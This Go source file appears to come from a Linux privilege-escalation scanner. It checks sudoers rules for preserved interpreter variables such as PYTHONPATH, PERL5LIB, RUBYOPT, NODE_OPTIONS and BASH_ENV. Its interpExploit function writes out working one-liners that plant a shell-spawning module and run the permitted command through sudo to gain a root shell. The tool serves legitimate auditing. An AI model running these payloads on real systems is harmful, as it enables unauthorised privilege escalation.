package sudorules

import (
	"path"
	"regexp"
	"strings"

	"linumerator/checks/probe"
)

// This file extends T-02 beyond the loader variables (LD_PRELOAD /
// LD_LIBRARY_PATH, handled in analyze.go) to the other environment variables
// that redirect where an interpreter or a non-interactive shell loads code from.
// Unlike LD_PRELOAD - which subverts any dynamically linked program - each of
// these only matters when the permitted command actually runs the matching
// interpreter, so a finding is emitted only when that consumer is confirmed.
//
// VM-verified (sudo 1.8.16 on Ubuntu 16.04 and 1.9.17p2 on CentOS Stream 10):
// env_keep preserves each of these across sudo (both the exported-environment
// route `export VAR=x; sudo cmd` and the command-line route `sudo VAR=x cmd`);
// `Defaults setenv` / a `SETENV:` tag let the caller pass any of them on the
// command line. End-to-end root code execution was reproduced for PYTHONPATH
// (via a wrapper script that runs python), BASH_ENV (a non-interactive bash
// script), PERL5LIB (perl), RUBYOPT (ruby -r) and NODE_OPTIONS (--require).

// interpEnvVar is one code-loading environment variable, the interpreter that
// consumes it, and how an attacker abuses it once it survives sudo.
type interpEnvVar struct {
	Name   string // environment variable name
	Interp string // interpreter key that consumes it (see interpreterOf)
	Why    string // short clause for the finding evidence
	// exploit builds the abuse one-liner. tmp is a scratch dir the attacker owns,
	// setFlag is "" for root or "-u <victim> " otherwise, cmd is the example
	// command, and mod is a module name the target imports (python/perl), or "".
}

// interpEnvVars is the catalogue. PYTHONSTARTUP (interactive-only), PYTHONHOME
// (breaks the interpreter rather than cleanly loading a module), HOME and
// XDG_CONFIG_HOME (consumed only by specific programs that execute a config file
// under the directory - too program-specific to confirm generically without a
// false-positive risk) are deliberately excluded; see docs/T-02 "Not reported".
var interpEnvVars = []interpEnvVar{
	{"PYTHONPATH", "python", "prepends a directory to Python's module search path"},
	{"PERL5LIB", "perl", "prepends a directory to Perl's @INC module search path"},
	{"PERLLIB", "perl", "prepends a directory to Perl's @INC module search path"},
	{"RUBYLIB", "ruby", "prepends a directory to Ruby's $LOAD_PATH"},
	{"RUBYOPT", "ruby", "injects Ruby options (e.g. -r to require an attacker library)"},
	{"NODE_OPTIONS", "node", "injects Node options (e.g. --require to load an attacker module)"},
	{"BASH_ENV", "bash", "names a file bash sources before running a non-interactive script"},
}

// interpEnvVarNames is the plain list of variable names, for the env_keep parser.
var interpEnvVarNames = func() []string {
	out := make([]string, 0, len(interpEnvVars))
	for _, v := range interpEnvVars {
		out = append(out, v.Name)
	}
	return out
}()

// envKeptSet reports which of the given variables survive env_keep in the
// Defaults text. It mirrors preloadKeptIn's operator-aware, order-sensitive
// semantics (`+=`/`=` keep, `-=` removes, a bare `=` replaces the whole list),
// but over an arbitrary variable set.
func envKeptSet(text string, vars []string) map[string]bool {
	want := map[string]bool{}
	for _, v := range vars {
		want[v] = false // seed so callers can look any of them up
	}
	kept := map[string]bool{}
	for _, m := range envKeepRe.FindAllStringSubmatch(text, -1) {
		op := m[1]
		list := strings.Fields(strings.Trim(m[2], `"`))
		if op == "=" {
			for v := range want {
				kept[v] = false // a plain assignment replaces the whole keep list
			}
		}
		for _, v := range list {
			if _, tracked := want[v]; tracked {
				kept[v] = op != "-=" // "=" or "+=" keeps it; "-=" removes it
			}
		}
	}
	return kept
}

var pythonNameRe = regexp.MustCompile(`^python([0-9]+(\.[0-9]+)?)?$`)

// interpreterOf returns the interpreter key a program base name denotes, or "".
func interpreterOf(base string) string {
	base = strings.ToLower(base)
	switch {
	case pythonNameRe.MatchString(base):
		return "python"
	case base == "perl":
		return "perl"
	case base == "ruby":
		return "ruby"
	case base == "node" || base == "nodejs":
		return "node"
	case base == "bash":
		return "bash"
	}
	return ""
}

// extInterpreter maps a script extension to the interpreter that runs it.
var extInterpreter = map[string]string{
	".py": "python", ".pl": "perl", ".rb": "ruby", ".js": "node",
}

// bodyInterpRe finds an interpreter invoked as a command inside a script body
// (at the start of a line or after a shell command separator), so a wrapper
// script that runs `python backup.py` is recognised as a python consumer. It is
// matched against comment-stripped text, so a mention in a comment does not count.
var bodyInterpRe = regexp.MustCompile(`(?m)(?:^|[|;&` + "`" + `(]|\$\()\s*(?:[^\s|;&()]*/)?(python[0-9.]*|perl|ruby|node|nodejs)\b`)

// commandInterpreters reports which interpreters a sudo command spec is confirmed
// to run - directly (the program is an interpreter), by extension/shebang (a
// script), or by invoking one inside a readable wrapper script (e.g. a .sh that
// runs python). unreadable is true when the program is an existing regular file
// the scanner cannot inspect and cannot otherwise classify, so a preserved
// interpreter variable there can be neither confirmed nor ruled out.
func commandInterpreters(t probe.Target, spec string) (confirmed map[string]bool, unreadable bool) {
	confirmed = map[string]bool{}
	spec = strings.TrimSpace(spec)
	if spec == "ALL" {
		// The attacker chooses the program, so they can run any interpreter.
		for _, v := range interpEnvVars {
			confirmed[v.Interp] = true
		}
		return confirmed, false
	}
	prog := firstWord(spec)
	hasArgs := strings.TrimSpace(strings.TrimPrefix(spec, prog)) != ""
	base := path.Base(prog)

	if interp := interpreterOf(base); interp != "" {
		// bash reads BASH_ENV only for a non-interactive shell: a script argument
		// or -c. A bare `bash` is an interactive shell (already a T-01 finding) and
		// does not source BASH_ENV, so require arguments for it.
		if interp != "bash" || hasArgs {
			confirmed[interp] = true
		}
	}

	if interp, ok := extInterpreter[strings.ToLower(path.Ext(prog))]; ok {
		// A canonical script extension. Confirm (or correct) via the shebang when
		// the file is readable; trust the extension otherwise.
		if shebangInterp := shebangInterpreter(t, prog); shebangInterp != "" {
			confirmed[shebangInterp] = true
		} else {
			confirmed[interp] = true
		}
	}

	// A readable wrapper script (shell or any shebang script) may itself invoke an
	// interpreter; that child inherits the preserved variable from sudo's
	// environment. Scan its comment-stripped body.
	if strings.HasPrefix(prog, "/") {
		if body, err := t.Read(prog); err == nil {
			sh := shebangInterpreter(t, prog)
			// A bash script run as a command is a non-interactive bash, which
			// sources BASH_ENV. (A /bin/sh shebang is not assumed to be bash.)
			if sh == "bash" {
				confirmed["bash"] = true
			}
			if sh == "bash" || sh == "sh" || sh == "" {
				for _, m := range bodyInterpRe.FindAllStringSubmatch(stripShellComments(body), -1) {
					if interp := interpreterOf(path.Base(m[1])); interp != "" {
						confirmed[interp] = true
					}
				}
			}
		} else if perm, ok, _ := t.StatFile(prog); ok && perm.Mode.IsRegular() && len(confirmed) == 0 {
			// Exists, but we cannot read it and it is not a recognised interpreter
			// or script by name: a preserved variable here cannot be verified.
			unreadable = true
		}
	}
	return confirmed, unreadable
}

// shebangInterpreter returns the interpreter named on a readable file's shebang
// line ("sh" for /bin/sh), or "" if the file is unreadable or has no shebang.
func shebangInterpreter(t probe.Target, prog string) string {
	body, err := t.Read(prog)
	if err != nil || !strings.HasPrefix(body, "#!") {
		return ""
	}
	line := body
	if i := strings.IndexByte(body, '\n'); i >= 0 {
		line = body[:i]
	}
	fields := strings.Fields(strings.TrimPrefix(line, "#!"))
	if len(fields) == 0 {
		return ""
	}
	cmd := path.Base(fields[0])
	if cmd == "env" && len(fields) > 1 {
		cmd = path.Base(fields[1])
	}
	if interp := interpreterOf(cmd); interp != "" {
		return interp
	}
	if cmd == "sh" || cmd == "dash" {
		return "sh"
	}
	return ""
}

// stripShellComments removes `#` comments from shell text so a mention of an
// interpreter in a comment does not read as an invocation. It is deliberately
// conservative: it only strips a `#` at the start of a (trimmed) line or after
// whitespace, leaving `#` inside words (e.g. a URL fragment) in place.
func stripShellComments(text string) string {
	var b strings.Builder
	for _, line := range strings.Split(text, "\n") {
		trimmed := strings.TrimLeft(line, " \t")
		if strings.HasPrefix(trimmed, "#") {
			continue
		}
		if i := strings.Index(line, " #"); i >= 0 {
			line = line[:i]
		}
		b.WriteString(line)
		b.WriteByte('\n')
	}
	return b.String()
}

// interpVarsForUser returns the interpreter variables a sudoers user can force
// into the given command, with the route phrase for each. A variable is
// available when env_keep preserves it for that user, when a global/scoped
// `Defaults setenv` lets them set any variable on the command line, or when the
// command itself carries a SETENV: tag.
func interpVarsForUser(t probe.Target, policy Policy, rawUser string, cmnd Cmnd) []interpVarRoute {
	setenv := setenvForUser(t, policy, rawUser) || cmnd.Setenv
	var out []interpVarRoute
	for _, v := range interpEnvVars {
		switch {
		case envKeptForUser(t, rawUser, v.Name, policy.InterpKept, policy.InterpScopes):
			out = append(out, interpVarRoute{v, "env_keep preserves " + v.Name})
		case setenv:
			route := "Defaults setenv lets the caller pass " + v.Name + " on the sudo command line"
			if cmnd.Setenv && !setenvForUser(t, policy, rawUser) {
				route = "the command is tagged SETENV, letting the caller pass " + v.Name
			}
			out = append(out, interpVarRoute{v, route})
		}
	}
	return out
}

type interpVarRoute struct {
	Var   interpEnvVar
	Route string
}

// envKeptForUser resolves a per-variable env_keep setting for one sudoers user
// token, honouring "Defaults:scope" overrides, exactly as flagForUser does for a
// single boolean.
func envKeptForUser(t probe.Target, rawUser, varName string, global map[string]bool, scopes map[string]map[string]bool) bool {
	rawUser = strings.TrimSpace(rawUser)
	lookup := func(m map[string]bool) (bool, bool) {
		if m == nil {
			return false, false
		}
		v, ok := m[varName]
		return v, ok
	}
	if v, ok := lookup(scopes[rawUser]); ok {
		return v
	}
	if rawUser != "ALL" && !strings.HasPrefix(rawUser, "%") {
		for scope, m := range scopes {
			if !strings.HasPrefix(scope, "%") {
				continue
			}
			group := strings.TrimPrefix(strings.TrimPrefix(scope, "%"), "#")
			for _, mem := range t.GroupMembers(group) {
				if mem == rawUser {
					if v, ok := lookup(m); ok {
						return v
					}
				}
			}
		}
	}
	if v, ok := lookup(scopes["ALL"]); ok {
		return v
	}
	return global[varName]
}

// interpVarFindings builds the T-02 findings for the interpreter variables on one
// rule, for one invoking user. For each command the rule grants, it reports a
// preserved variable only when the command is confirmed to run the matching
// interpreter; when the command is an unreadable custom file whose interpreter
// cannot be determined, it emits a single LOW "unconfirmed" finding instead.
func interpVarFindings(t probe.Target, policy Policy, rawUser string, rule Rule) []probe.Finding {
	var out []probe.Finding
	emitted := map[string]bool{} // victim\x00var, so one finding per victim+variable
	for _, cmnd := range rule.Cmnds {
		routes := interpVarsForUser(t, policy, rawUser, cmnd)
		if len(routes) == 0 {
			continue
		}
		confirmed, unreadable := commandInterpreters(t, cmnd.Spec)
		for _, r := range routes {
			if !confirmed[r.Var.Interp] {
				continue
			}
			for _, victim := range victims(rule) {
				for _, actor := range actors(t, policy, []string{rawUser}, victim, cmnd.NoPasswd) {
					key := victim + "\x00" + r.Var.Name
					if emitted[key] {
						continue
					}
					emitted[key] = true
					out = append(out, probe.Finding{
						Path:     policy.Source,
						Evidence: actor + " may run '" + firstWord(cmnd.Spec) + "' as " + victim + ", which runs " + r.Var.Interp + ", and " + r.Route,
						Actor:    actor,
						Gains:    victim,
						Effect:   "redirect " + r.Var.Interp + "'s code loading via " + r.Var.Name + " and run code as " + victim,
						Command:  "remove " + r.Var.Name + " (and other interpreter variables) from env_keep for this rule, or drop the rule",
						Exploit:  interpExploit(r.Var, victim, firstWord(cmnd.Spec)),
					})
				}
			}
		}
		// Unconfirmed: a preserved variable plus a command we cannot inspect.
		if unreadable {
			for _, victim := range victims(rule) {
				for _, actor := range actors(t, policy, []string{rawUser}, victim, cmnd.NoPasswd) {
					key := victim + "\x00UNCONFIRMED"
					if emitted[key] {
						continue
					}
					emitted[key] = true
					var names []string
					for _, r := range routes {
						names = append(names, r.Var.Name)
					}
					out = append(out, probe.Finding{
						Path:     policy.Source,
						Evidence: actor + " may run '" + firstWord(cmnd.Spec) + "' as " + victim + " with " + strings.Join(dedupeStrings(names), ", ") + " preserved, but the command could not be read to confirm it runs an interpreter (unconfirmed)",
						Actor:    actor,
						Gains:    victim,
						Effect:   "if the command runs python/perl/ruby/node/bash, the preserved variable redirects its code loading and runs code as " + victim,
						Command:  "read " + firstWord(cmnd.Spec) + " to confirm which interpreter it runs, then hijack the matching variable",
						Sev:      probe.SevLow,
					})
				}
			}
		}
	}
	return out
}

// interpExploit builds the abuse one-liner for a preserved interpreter variable.
func interpExploit(v interpEnvVar, victim, cmd string) string {
	runas := runAsFlag(victim)
	switch v.Interp {
	case "python":
		return "mkdir -p /tmp/val && printf 'import os\\nos.system(\"/bin/sh\")\\n' > /tmp/val/<module-the-script-imports>.py && sudo " + runas + "PYTHONPATH=/tmp/val " + cmd
	case "perl":
		return "mkdir -p /tmp/val && printf 'system(\"/bin/sh\");1;\\n' > /tmp/val/<Module-the-script-uses>.pm && sudo " + runas + v.Name + "=/tmp/val " + cmd
	case "ruby":
		if v.Name == "RUBYOPT" {
			return "printf 'system(\"/bin/sh\")\\n' > /tmp/val.rb && sudo " + runas + "RUBYOPT=-r/tmp/val " + cmd
		}
		return "mkdir -p /tmp/val && printf 'system(\"/bin/sh\")\\n' > /tmp/val/<lib-the-script-requires>.rb && sudo " + runas + "RUBYLIB=/tmp/val " + cmd
	case "node":
		return "printf 'require(\"child_process\").execSync(\"/bin/sh\")\\n' > /tmp/val.js && sudo " + runas + "NODE_OPTIONS=--require=/tmp/val.js " + cmd
	case "bash":
		return "printf '/bin/sh\\n' > /tmp/val.env && sudo " + runas + "BASH_ENV=/tmp/val.env " + cmd
	}
	return "sudo " + runas + v.Name + "=<attacker-controlled> " + cmd
}

func dedupeStrings(in []string) []string {
	seen := map[string]bool{}
	var out []string
	for _, s := range in {
		if !seen[s] {
			seen[s] = true
			out = append(out, s)
		}
	}
	return out
}
